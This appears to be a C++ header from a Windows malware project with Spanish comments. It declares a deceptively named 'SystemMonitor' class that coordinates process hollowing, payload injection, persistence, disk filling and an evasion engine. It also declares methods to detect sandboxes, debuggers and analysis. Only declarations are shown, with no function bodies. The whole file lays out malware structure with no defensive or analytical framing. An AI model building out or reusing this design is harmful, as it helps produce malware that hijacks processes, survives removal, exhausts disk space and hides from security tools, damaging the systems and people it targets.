#pragma once

#include <windows.h>
#include <string>
#include <atomic>
// Removed thread inclusion
#include <memory>

// Forward declarations
class ProcessHollower;
class PersistenceManager;
class DiskFiller;
class EvasionEngine;

class SystemMonitor {
private:
    HANDLE globalMutex;
    std::unique_ptr<ProcessHollower> processHollower;
    std::unique_ptr<PersistenceManager> persistenceManager;
    std::unique_ptr<DiskFiller> diskFiller;
    std::unique_ptr<EvasionEngine> evasionEngine;
    
    // Estado
    std::atomic<bool> running;
    std::atomic<bool> hollowedMode;
    HANDLE monitoringThread;
    HANDLE injectionThread;
    
    // Configuración
    std::string payloadPath;
    int maxInjections;
    int injectionDelay;
    
    // Métodos internos
    void Initialize();
    void MonitoringFunction();
    void InjectionFunction();
    bool CheckSandboxEnvironment() const;
    bool CheckDebuggers() const;
    bool IsBeingAnalyzed() const;
    
public:
    SystemMonitor();
    ~SystemMonitor();
    
    // Modos de operación
    bool RunAsMaster();
    bool RunAsHollowed();
    
    // Control
    bool Start();
    bool Stop();
    
    // Configuración
    void SetMaxInjections(int max);
    void SetInjectionDelay(int delay);
    
    // Estado
    bool IsRunning() const;
    bool IsHollowedMode() const;
    std::string GetModeString() const;
    
    // Utilitarios
    static bool IsProcessElevated();
    static std::string GetSystemInfo();
    static bool CreateMutex(const std::string& name);
    
private:
    // Prevenir copia
    SystemMonitor(const SystemMonitor&) = delete;
    SystemMonitor& operator=(const SystemMonitor&) = delete;
};